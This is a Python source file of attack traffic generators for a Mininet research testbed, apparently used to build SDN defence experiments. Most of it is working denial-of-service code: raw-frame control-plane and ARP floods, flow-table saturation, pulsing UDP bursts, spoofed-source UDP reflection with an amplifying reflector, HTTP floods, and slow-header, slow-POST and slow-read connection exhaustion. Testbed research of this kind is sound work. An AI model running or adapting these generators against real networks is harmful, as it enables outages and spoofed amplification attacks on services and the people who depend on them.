"""Attack traffic generators of the testbed that no standard tool provides in the needed form
(standard library only, Python >= 3.8, run inside a Mininet host as root).

Every mode runs until --duration has passed or SIGTERM / SIGINT arrives and then writes what it
actually did to --stats (JSON: packets / bytes sent, errors, mode-specific counters, start and end
time), so that the scenario log can record the achieved intensity next to the set one.

  unknown-dst   raw Ethernet frames: UDP to random addresses of --net (no host has them) with random
                destination MACs and ports; every frame is a table miss and a Packet-In for which
                no rule can be installed (control-plane flood)
  arp           raw ARP requests (broadcast) for random target addresses of --targets; the
                controller sees every one as a Packet-In and answers only for known hosts
                (control-plane flood)
  keepalive     UDP from one socket to --dst hosts on distinct destination ports: --new-rate new
                5-tuples per second up to --max-flows, and every existing one is sent one packet
                again every --refresh seconds (< the idle timeout of reactive rules), so that the
                rules stay in the tables and the tables fill up to their limit (flow-table saturation)
  pulse         UDP bursts on one 5-tuple: --burst-rate packets/s for --on seconds every --period
                seconds (low-rate pulsing DoS)
  reflect-req   raw Ethernet frames: UDP requests to --reflectors with the source address of the
                victim (spoofed), from a few fixed source ports; the reflectors answer the victim
  reflector     UDP server: answers every request with --amp times its size (in datagrams of at
                most 1400 bytes) to the request's source address
  http-flood    --conns keep-alive HTTP connections to --dst:--port sending GET requests, at most
                --rate requests/s in total (application-layer flood)
  slow-http     up to --conns connections opened at --open-rate per second, each sending an
                incomplete request and one more header line every --interval seconds (slow HTTP;
                a closed connection is opened again)
  http-server   HTTP/1.1 keep-alive server answering every GET with --body bytes (the attacker's
                service in the hijack scenario)
  slow-clients  legitimate slow clients of one host: the curl transfers of --slots, each started again
                when it ends, until --duration has passed; one JSON line per transfer to --out

    python3 attackgen.py unknown-dst --iface h3-eth0 --rate 2000 --duration 30 --seed 7 \
        --net 10.0.200.0/21 --stats /tmp/a.json
"""
import argparse
import asyncio
import errno
import ipaddress
import json
import os
import random
import signal
import socket
import struct
import subprocess
import sys
import time

STOP = {"flag": False}


def _on_signal(*_):
    STOP["flag"] = True


def install_signals():
    for s in (signal.SIGTERM, signal.SIGINT):
        signal.signal(s, _on_signal)


class Stats(object):
    def __init__(self, mode):
        self.d = {"mode": mode, "t_start": time.time(), "packets": 0, "bytes": 0, "errors": 0}

    def add(self, key, v=1):
        self.d[key] = self.d.get(key, 0) + v

    def set_max(self, key, v):
        if v > self.d.get(key, 0):
            self.d[key] = v

    def write(self, path):
        self.d["t_end"] = time.time()
        self.d["seconds"] = round(self.d["t_end"] - self.d["t_start"], 3)
        if not path:
            return
        tmp = path + ".tmp"
        with open(tmp, "w") as fh:
            json.dump(self.d, fh, sort_keys=True)
        os.replace(tmp, path)


# ------------------------------------------------------------------ packets
def mac_bytes(mac):
    return bytes(int(x, 16) for x in mac.split(":"))


def ip_checksum(header):
    s = sum(struct.unpack("!10H", header))
    s = (s >> 16) + (s & 0xFFFF)
    s += s >> 16
    return (~s) & 0xFFFF


def ipv4_udp_frame(dst_mac, src_mac, src_ip, dst_ip, sport, dport, payload, ident=0, ttl=64):
    """Ethernet + IPv4 + UDP (UDP checksum 0, allowed for IPv4)."""
    udp_len = 8 + len(payload)
    total = 20 + udp_len
    hdr = struct.pack("!BBHHHBBH4s4s", 0x45, 0, total, ident & 0xFFFF, 0, ttl, 17, 0,
                      socket.inet_aton(src_ip), socket.inet_aton(dst_ip))
    hdr = hdr[:10] + struct.pack("!H", ip_checksum(hdr)) + hdr[12:]
    return dst_mac + src_mac + b"\x08\x00" + hdr + struct.pack("!HHHH", sport, dport, udp_len, 0) + payload


def arp_request_frame(src_mac, src_ip, target_ip):
    eth = b"\xff" * 6 + src_mac + b"\x08\x06"
    arp = struct.pack("!HHBBH6s4s6s4s", 1, 0x0800, 6, 4, 1, src_mac, socket.inet_aton(src_ip), b"\x00" * 6,
                      socket.inet_aton(target_ip))
    return eth + arp


def random_ip(rng, net):
    n = ipaddress.ip_network(net, strict=False)
    if n.num_addresses <= 2:
        return str(n.network_address)
    return str(n.network_address + rng.randrange(1, n.num_addresses - 1))


def iface_mac(iface):
    with open("/sys/class/net/%s/address" % iface) as fh:
        return fh.read().strip()


# ------------------------------------------------------------------ pacing
class Pacer(object):
    """Packets due since the start at a constant rate, released in slices of 5 ms."""

    def __init__(self, rate, t0=None):
        self.rate = float(rate)
        self.t0 = time.perf_counter() if t0 is None else t0
        self.sent = 0

    def due(self, now=None):
        now = time.perf_counter() if now is None else now
        return max(0, int((now - self.t0) * self.rate) - self.sent)

    def wait(self):
        time.sleep(0.005)


def raw_socket(iface):
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    s.bind((iface, 0))
    return s


def send_raw(sock, frame, stats):
    try:
        sock.send(frame)
        stats.add("packets")
        stats.add("bytes", len(frame))
        return True
    except OSError as exc:
        stats.add("errors")
        if exc.errno in (errno.ENOBUFS, errno.EAGAIN, errno.ENOMEM):
            time.sleep(0.001)          # device queue full: drop this one, keep the pace
            return False
        raise


def run_raw(args, stats, make_frame):
    sock = raw_socket(args.iface)
    pacer = Pacer(args.rate)
    end = time.perf_counter() + args.duration
    while not STOP["flag"] and time.perf_counter() < end:
        n = pacer.due()
        for _ in range(min(n, 5000)):
            send_raw(sock, make_frame(), stats)
            pacer.sent += 1
        pacer.wait()
    sock.close()


def mode_unknown_dst(args, stats):
    rng = random.Random(args.seed)
    src_mac = mac_bytes(iface_mac(args.iface))
    src_ip = args.src_ip
    payload = b"\x00" * args.size

    def frame():
        dst_mac = bytes([0x02] + [rng.randrange(256) for _ in range(5)])
        return ipv4_udp_frame(dst_mac, src_mac, src_ip, random_ip(rng, args.net), rng.randrange(1024, 65535),
                              rng.randrange(1, 65535), payload, ident=rng.randrange(65536))
    run_raw(args, stats, frame)


def mode_arp(args, stats):
    rng = random.Random(args.seed)
    src_mac = mac_bytes(iface_mac(args.iface))
    nets = [n.strip() for n in args.targets.split(",") if n.strip()]

    def frame():
        return arp_request_frame(src_mac, args.src_ip, random_ip(rng, rng.choice(nets)))
    run_raw(args, stats, frame)


def mode_reflect_req(args, stats):
    rng = random.Random(args.seed)
    src_mac = mac_bytes(iface_mac(args.iface))
    refl = []
    for item in args.reflectors.split(","):
        ip, mac, port = item.split("/")
        refl.append((ip, mac_bytes(mac), int(port)))
    sports = [rng.randrange(1024, 65535) for _ in range(max(1, args.sports))]
    payload = b"\x00" * args.size
    i = [0]

    def frame():
        ip, mac, port = refl[i[0] % len(refl)]
        sport = sports[(i[0] // len(refl)) % len(sports)]
        i[0] += 1
        return ipv4_udp_frame(mac, src_mac, args.victim_ip, ip, sport, port, payload, ident=i[0])
    run_raw(args, stats, frame)


def mode_keepalive(args, stats):
    dsts = [d.strip() for d in args.dst.split(",") if d.strip()]
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 4 << 20)
    payload = b"\x00" * args.size
    flows = []                                  # (dst, port)
    new = Pacer(args.new_rate)
    end = time.perf_counter() + args.duration
    nxt = 0                                     # next flow to refresh
    credit = 0.0                                # refreshes due (every flow once per --refresh s)
    last = time.perf_counter()
    port_span = 65535 - args.port_base
    while not STOP["flag"] and time.perf_counter() < end:
        now = time.perf_counter()
        credit += (now - last) * len(flows) / max(0.5, args.refresh)
        last = now
        if len(flows) < args.max_flows:
            for _ in range(min(new.due(now), args.max_flows - len(flows), 5000)):
                k = len(flows)
                flows.append((dsts[k % len(dsts)], args.port_base + (k // len(dsts)) % port_span))
                try:
                    sock.sendto(payload, flows[-1])
                    stats.add("packets")
                    stats.add("bytes", len(payload) + 28)
                except OSError:
                    stats.add("errors")
                new.sent += 1
            stats.set_max("flows", len(flows))
        k = min(int(credit), 20000)
        credit -= k
        for _ in range(k):
            if nxt >= len(flows):
                nxt = 0
            try:
                sock.sendto(payload, flows[nxt])
                stats.add("packets")
                stats.add("bytes", len(payload) + 28)
            except OSError:
                stats.add("errors")
            nxt += 1
            stats.add("refreshes")
        time.sleep(0.005)
    sock.close()


def mode_pulse(args, stats):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8 << 20)
    sock.bind(("0.0.0.0", args.sport))
    payload = b"\x00" * args.size
    end = time.perf_counter() + args.duration
    while not STOP["flag"] and time.perf_counter() < end:
        t_burst = time.perf_counter()
        pacer = Pacer(args.burst_rate, t_burst)
        while not STOP["flag"] and time.perf_counter() < min(end, t_burst + args.on):
            for _ in range(min(pacer.due(), 5000)):
                try:
                    sock.sendto(payload, (args.dst, args.dport))
                    stats.add("packets")
                    stats.add("bytes", len(payload) + 28)
                except OSError:
                    stats.add("errors")
                pacer.sent += 1
            time.sleep(0.001)
        stats.add("bursts")
        rest = t_burst + args.period - time.perf_counter()
        while rest > 0 and not STOP["flag"]:
            time.sleep(min(0.05, rest))
            rest = t_burst + args.period - time.perf_counter()
    sock.close()


def mode_reflector(args, stats):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.bind((args.bind, args.port))
    sock.settimeout(0.2)
    while not STOP["flag"]:
        try:
            data, addr = sock.recvfrom(4096)
        except socket.timeout:
            continue
        except OSError:
            stats.add("errors")
            continue
        stats.add("requests")
        left = max(1, int(len(data) * args.amp))
        while left > 0:
            n = min(1400, left)
            try:
                sock.sendto(b"\x00" * n, addr)
                stats.add("packets")
                stats.add("bytes", n + 28)
            except OSError:
                stats.add("errors")
            left -= n
    sock.close()


# ------------------------------------------------------------------ HTTP
def http_request(host, i):
    return b"GET /?r=%d HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n" % (i, host.encode())


async def _http_conn(args, stats, bucket, k):
    i = 0
    while not STOP["flag"]:
        try:
            reader, writer = await asyncio.wait_for(asyncio.open_connection(args.dst, args.port), 3.0)
        except (OSError, asyncio.TimeoutError):
            stats.add("connect_errors")
            await asyncio.sleep(0.2)
            continue
        stats.add("connections")
        try:
            while not STOP["flag"]:
                await bucket.take()
                writer.write(http_request(args.dst, k * 1000003 + i))
                i += 1
                await writer.drain()
                head = await asyncio.wait_for(reader.readuntil(b"\r\n\r\n"), 5.0)
                length = 0
                for line in head.split(b"\r\n"):
                    if line.lower().startswith(b"content-length:"):
                        length = int(line.split(b":", 1)[1])
                await asyncio.wait_for(reader.readexactly(length), 5.0)
                stats.add("requests")
                stats.add("response_bytes", len(head) + length)
        except (OSError, asyncio.TimeoutError, asyncio.IncompleteReadError, asyncio.LimitOverrunError, ValueError):
            stats.add("errors")
        finally:
            writer.close()


class AsyncBucket(object):
    def __init__(self, rate):
        self.rate = float(rate)
        self.t0 = time.perf_counter()
        self.n = 0

    async def take(self):
        if self.rate <= 0:
            return
        while True:
            due = (time.perf_counter() - self.t0) * self.rate
            if self.n < due:
                self.n += 1
                return
            await asyncio.sleep(max(0.001, (self.n - due) / self.rate))


async def _run_for(coros, duration):
    tasks = [asyncio.ensure_future(c) for c in coros]
    end = time.perf_counter() + duration
    while not STOP["flag"] and time.perf_counter() < end:
        await asyncio.sleep(0.1)
    STOP["flag"] = True
    for t in tasks:
        t.cancel()
    await asyncio.gather(*tasks, return_exceptions=True)


# Article D2, series with flash crowds at random places (docs/article_d2/protocol_random.md, section 2): sessions of the
# realistic flash crowd (pages by Zipf, s = 1, over the pages of the bounded server) or of the attack that mimics it
# (--paths big: every request to /big). Each session keeps its own keep-alive connection and waits an exponential pause
# of mean 1 / rate before each request; a session idle longer than the server's KeepAliveTimeout (5 s) opens a new
# connection, as a browser does. Deviation 1 of the series (decision log, 09.11): /big is not among the pages of the
# realistic flash crowd -- with it (6.8 % of the requests, mean answer about 90 kB) every crowd of the declared
# 100-600 requests/s saturated the server (about 8 MB/s), and the sessions delivered 0.22 request/s against 0.5-2
# (technical run 2199, check of section 7); one correction by section 7 of the protocol, before the series.
SESSION_PAGES = ("/", "/p1", "/p2", "/p3", "/p4")
KEEPALIVE_S = 5.0


async def _session(args, stats, rng, k):
    pages = ["/big"] if args.paths == "big" else list(SESSION_PAGES)
    weights = [1.0 / (j + 1) for j in range(len(pages))]
    reader = writer = None
    last, i = 0.0, 0
    try:
        while not STOP["flag"]:
            await asyncio.sleep(rng.expovariate(args.rate))
            if STOP["flag"]:
                break
            if writer is not None and (time.perf_counter() - last > KEEPALIVE_S - 0.5 or reader.at_eof()):
                writer.close()
                writer = None
                stats.add("reconnects")
            if writer is None:
                try:
                    reader, writer = await asyncio.wait_for(asyncio.open_connection(args.dst, args.port), 3.0)
                except (OSError, asyncio.TimeoutError):
                    stats.add("connect_errors")
                    writer = None
                    continue
                stats.add("connections")
            path = rng.choices(pages, weights)[0]
            try:
                writer.write(b"GET %s?u=%d HTTP/1.1\r\nHost: %s\r\nConnection: keep-alive\r\n\r\n"
                             % (path.encode(), k * 1000003 + i, args.dst.encode()))
                i += 1
                await writer.drain()
                head = await asyncio.wait_for(reader.readuntil(b"\r\n\r\n"), 10.0)
                length = 0
                for line in head.split(b"\r\n"):
                    if line.lower().startswith(b"content-length:"):
                        length = int(line.split(b":", 1)[1])
                await asyncio.wait_for(reader.readexactly(length), 30.0)
                stats.add("requests")
                stats.add("response_bytes", len(head) + length)
                last = time.perf_counter()
            except (OSError, asyncio.TimeoutError, asyncio.IncompleteReadError, asyncio.LimitOverrunError, ValueError):
                stats.add("errors")
                writer.close()
                writer = None
    finally:
        if writer is not None:
            writer.close()


def mode_sessions(args, stats):
    rng = random.Random(args.seed)
    rngs = [random.Random(rng.random()) for _ in range(args.sessions)]
    asyncio.run(_run_for([_session(args, stats, rngs[k], k) for k in range(args.sessions)], args.duration))


def mode_http_flood(args, stats):
    bucket = AsyncBucket(args.rate)
    asyncio.run(_run_for([_http_conn(args, stats, bucket, k) for k in range(args.conns)], args.duration))


async def _slow_conn(args, stats, rng, open_bucket, state):
    while not STOP["flag"]:
        await open_bucket.take()
        try:
            reader, writer = await asyncio.wait_for(asyncio.open_connection(args.dst, args.port), 3.0)
        except (OSError, asyncio.TimeoutError):
            stats.add("connect_errors")
            await asyncio.sleep(0.5)
            continue
        stats.add("connections")
        state["open"] += 1
        stats.set_max("open_max", state["open"])
        try:
            writer.write(b"GET /?s=%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\n"
                         % (rng.randrange(1 << 30), args.dst.encode()))
            await writer.drain()
            while not STOP["flag"]:
                await asyncio.sleep(args.interval * (0.8 + 0.4 * rng.random()))
                if reader.at_eof():
                    break
                writer.write(b"X-%d: %d\r\n" % (rng.randrange(1 << 20), rng.randrange(1 << 20)))
                await writer.drain()
                stats.add("lines")
        except (OSError, asyncio.TimeoutError):
            stats.add("errors")
        finally:
            state["open"] -= 1
            writer.close()


def mode_slow_http(args, stats):
    rng = random.Random(args.seed)
    open_bucket = AsyncBucket(args.open_rate)
    state = {"open": 0}
    asyncio.run(_run_for([_slow_conn(args, stats, rng, open_bucket, state) for _ in range(args.conns)],
                         args.duration))


# Article D2, series with unseen variants (docs/article_d2/protocol_unseen.md, section 2)
async def _slow_post_conn(args, stats, rng, open_bucket, state):
    """A whole POST header with a large Content-Length, then the body one byte at a time."""
    while not STOP["flag"]:
        await open_bucket.take()
        try:
            reader, writer = await asyncio.wait_for(asyncio.open_connection(args.dst, args.port), 3.0)
        except (OSError, asyncio.TimeoutError):
            stats.add("connect_errors")
            await asyncio.sleep(0.5)
            continue
        stats.add("connections")
        state["open"] += 1
        stats.set_max("open_max", state["open"])
        try:
            writer.write(b"POST /upload?s=%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\n"
                         b"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\n\r\n"
                         % (rng.randrange(1 << 30), args.dst.encode(), args.content_length))
            await writer.drain()
            sent = 0
            while not STOP["flag"] and sent < args.content_length:
                await asyncio.sleep(args.interval * (0.8 + 0.4 * rng.random()))
                if reader.at_eof():
                    break
                writer.write(b"a")
                await writer.drain()
                sent += 1
                stats.add("body_bytes")
        except (OSError, asyncio.TimeoutError):
            stats.add("errors")
        finally:
            state["open"] -= 1
            writer.close()


def mode_slow_post(args, stats):
    rng = random.Random(args.seed)
    open_bucket = AsyncBucket(args.open_rate)
    state = {"open": 0}
    asyncio.run(_run_for([_slow_post_conn(args, stats, rng, open_bucket, state) for _ in range(args.conns)],
                         args.duration))


async def _slow_read_conn(args, stats, rng, state):
    """Whole GETs of a large answer over a socket with a small receive buffer, read a little at a time."""
    loop = asyncio.get_running_loop()
    while not STOP["flag"]:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, args.rcvbuf)      # before connect: a small window
        sock.setblocking(False)
        try:
            await asyncio.wait_for(loop.sock_connect(sock, (args.dst, args.port)), 3.0)
            reader, writer = await asyncio.open_connection(sock=sock, limit=args.rcvbuf)
        except (OSError, asyncio.TimeoutError):
            sock.close()
            stats.add("connect_errors")
            await asyncio.sleep(0.5)
            continue
        stats.add("connections")
        state["open"] += 1
        stats.set_max("open_max", state["open"])
        try:
            while not STOP["flag"]:
                writer.write(b"GET %s?s=%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\n\r\n"
                             % (args.path.encode(), rng.randrange(1 << 30), args.dst.encode()))
                await writer.drain()
                got = 0
                while not STOP["flag"] and got < (1 << 20):
                    data = await reader.read(rng.randint(args.read_min, args.read_max))
                    if not data:
                        raise ConnectionError("closed by the server")
                    got += len(data)
                    stats.add("read_bytes", len(data))
                    await asyncio.sleep(rng.uniform(args.gap_min, args.gap_max))
        except (OSError, asyncio.TimeoutError, ConnectionError):
            stats.add("errors")
        finally:
            state["open"] -= 1
            writer.close()


def mode_slow_read(args, stats):
    rng = random.Random(args.seed)
    state = {"open": 0}
    asyncio.run(_run_for([_slow_read_conn(args, stats, rng, state) for _ in range(args.conns)], args.duration))


def mode_pulse_feint(args, stats):
    """UDP bursts whose period and length are drawn anew in every cycle."""
    rng = random.Random(args.seed)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8 << 20)
    sock.bind(("0.0.0.0", args.sport))
    payload = b"\x00" * args.size
    end = time.perf_counter() + args.duration
    while not STOP["flag"] and time.perf_counter() < end:
        period = rng.uniform(args.period_min, args.period_max)
        on = rng.uniform(args.on_min, min(args.on_max, period))
        t_burst = time.perf_counter()
        pacer = Pacer(args.burst_rate, t_burst)
        while not STOP["flag"] and time.perf_counter() < min(end, t_burst + on):
            for _ in range(min(pacer.due(), 5000)):
                try:
                    sock.sendto(payload, (args.dst, args.dport))
                    stats.add("packets")
                    stats.add("bytes", len(payload) + 28)
                except OSError:
                    stats.add("errors")
                pacer.sent += 1
            time.sleep(0.001)
        stats.add("bursts")
        rest = t_burst + period - time.perf_counter()
        while rest > 0 and not STOP["flag"]:
            time.sleep(min(0.05, rest))
            rest = t_burst + period - time.perf_counter()
    sock.close()


def mode_http_server(args, stats):
    body = b"x" * args.body
    resp = (b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: %d\r\n\r\n" % len(body)) + body

    async def handle(reader, writer):
        stats.add("connections")
        try:
            while True:
                try:
                    await asyncio.wait_for(reader.readuntil(b"\r\n\r\n"), 30.0)
                except (asyncio.IncompleteReadError, asyncio.LimitOverrunError, asyncio.TimeoutError):
                    break
                writer.write(resp)
                await writer.drain()
                stats.add("requests")
                stats.add("bytes", len(resp))
        except (ConnectionError, OSError):
            pass
        finally:
            writer.close()

    async def main():
        server = await asyncio.start_server(handle, args.bind, args.port, backlog=4096)
        while not STOP["flag"]:
            await asyncio.sleep(0.2)
        server.close()
    asyncio.run(main())


# Article D2, experiment [O] 1 with real web servers (docs/article_d2/protocol_o1.md, section 4): the legitimate slow
# clients of one host. Every slot of --slots (JSON list of {"slot", "argv"}: the curl command lines built by
# stand/mininet/attacks.py, curl_argv) runs one transfer and starts it again when it ends, until --duration has passed.
# Each transfer gets what is left of the episode as its time limit (curl --max-time), so that the transfers cut by the
# end of the episode report what they did as well (curl -w); a transfer is not started with less than SLOW_MIN_LEFT_S
# left. One JSON line per transfer goes to --out: slot, start and end (time.time), return code, the write-out line and
# whether it was killed. On SIGTERM no transfer is started any more, the running ones get SLOW_GRACE_S to end by their
# limit, then they are killed.
SLOW_MIN_LEFT_S = 1.0
SLOW_GRACE_S = 1.5


def mode_slow_clients(args, stats):
    with open(args.slots) as fh:
        slots = json.load(fh)
    deadline = time.time() + args.duration
    running = {}                                # slot -> (Popen, start time, slot)
    out = open(args.out, "a")

    def spawn(spec):
        left = deadline - time.time()
        if left < SLOW_MIN_LEFT_S:
            return
        try:
            proc = subprocess.Popen(list(spec["argv"]) + ["--max-time", "%.3f" % left], stdout=subprocess.PIPE,
                                    stderr=subprocess.DEVNULL)
        except OSError:
            stats.add("errors")
            return
        running[spec["slot"]] = (proc, time.time(), spec)
        stats.add("spawned")

    def record(slot, proc, start, killed):
        text = proc.communicate()[0].decode("ascii", "replace").strip()
        out.write(json.dumps(dict(slot=slot, start=round(start, 3), end=round(time.time(), 3), rc=proc.returncode,
                                  out=text, killed=killed), sort_keys=True) + "\n")
        out.flush()
        stats.add("killed" if killed else "transfers")

    try:
        for spec in slots:
            spawn(spec)
        stop_at = None
        while running:
            now = time.time()
            if STOP["flag"] and stop_at is None:
                stop_at = now
            late = stop_at is not None and now > stop_at + SLOW_GRACE_S
            for slot, (proc, start, spec) in list(running.items()):
                if proc.poll() is None and not late:
                    continue
                del running[slot]
                killed = proc.poll() is None
                if killed:
                    proc.kill()
                record(slot, proc, start, killed)
                if stop_at is None and not killed:
                    spawn(spec)
            time.sleep(0.05)
    finally:
        for proc, _start, _spec in running.values():    # stopped by an error: leave no transfer behind
            if proc.poll() is None:
                proc.kill()
        out.close()


MODES = {"unknown-dst": mode_unknown_dst, "arp": mode_arp, "keepalive": mode_keepalive, "pulse": mode_pulse,
         "reflect-req": mode_reflect_req, "reflector": mode_reflector, "http-flood": mode_http_flood,
         "sessions": mode_sessions,
         "slow-http": mode_slow_http, "http-server": mode_http_server, "slow-post": mode_slow_post,
         "slow-read": mode_slow_read, "pulse-feint": mode_pulse_feint, "slow-clients": mode_slow_clients}


def parser():
    ap = argparse.ArgumentParser(description="DT-CATGARD attack traffic generators")
    ap.add_argument("mode", choices=sorted(MODES))
    ap.add_argument("--stats", default=None, help="JSON file written at the end")
    ap.add_argument("--duration", type=float, default=30.0)
    ap.add_argument("--seed", type=int, default=0)
    ap.add_argument("--iface", default=None)
    ap.add_argument("--rate", type=float, default=1000.0, help="packets (or requests) per second")
    ap.add_argument("--size", type=int, default=32, help="UDP payload bytes")
    ap.add_argument("--src-ip", default=None)
    ap.add_argument("--net", default="10.0.200.0/21")
    ap.add_argument("--targets", default="10.0.0.0/24")
    ap.add_argument("--dst", default=None)
    ap.add_argument("--dport", type=int, default=5002)
    ap.add_argument("--sport", type=int, default=0)
    ap.add_argument("--port", type=int, default=8000)
    ap.add_argument("--port-base", type=int, default=20000)
    ap.add_argument("--new-rate", type=float, default=300.0)
    ap.add_argument("--max-flows", type=int, default=20000)
    ap.add_argument("--refresh", type=float, default=5.0)
    ap.add_argument("--burst-rate", type=float, default=20000.0)
    ap.add_argument("--on", type=float, default=0.2)
    ap.add_argument("--period", type=float, default=1.0)
    ap.add_argument("--reflectors", default="", help="ip/mac/port,ip/mac/port,...")
    ap.add_argument("--victim-ip", default=None)
    ap.add_argument("--sports", type=int, default=2)
    ap.add_argument("--amp", type=float, default=10.0)
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--conns", type=int, default=20)
    ap.add_argument("--open-rate", type=float, default=50.0)
    ap.add_argument("--interval", type=float, default=7.0)
    ap.add_argument("--body", type=int, default=20000)
    # article D2, series with unseen variants
    ap.add_argument("--content-length", type=int, default=100000)
    ap.add_argument("--rcvbuf", type=int, default=4096)
    ap.add_argument("--read-min", type=int, default=64)
    ap.add_argument("--read-max", type=int, default=512)
    ap.add_argument("--gap-min", type=float, default=1.0)
    ap.add_argument("--gap-max", type=float, default=2.0)
    ap.add_argument("--path", default="/big")
    ap.add_argument("--period-min", type=float, default=0.5)
    ap.add_argument("--period-max", type=float, default=4.0)
    ap.add_argument("--on-min", type=float, default=0.05)
    ap.add_argument("--on-max", type=float, default=0.5)
    # article D2, series with flash crowds at random places
    ap.add_argument("--sessions", type=int, default=10, help="sessions mode: sessions of this host")
    ap.add_argument("--paths", choices=("zipf", "big"), default="zipf", help="sessions mode: pages by Zipf, or /big only")
    # article D2, experiment [O] 1
    ap.add_argument("--slots", default=None, help="slow-clients mode: JSON list of {slot, argv} (curl command lines)")
    ap.add_argument("--out", default=None, help="slow-clients mode: JSON lines written, one per transfer")
    return ap


def main(argv=None):
    args = parser().parse_args(argv)
    install_signals()
    stats = Stats(args.mode)
    try:
        MODES[args.mode](args, stats)
    except Exception as exc:          # record why the generator stopped; the episode log shows it
        stats.d["failure"] = "%s: %s" % (type(exc).__name__, exc)
        stats.write(args.stats)
        raise
    stats.write(args.stats)
    return 0


if __name__ == "__main__":
    sys.exit(main())
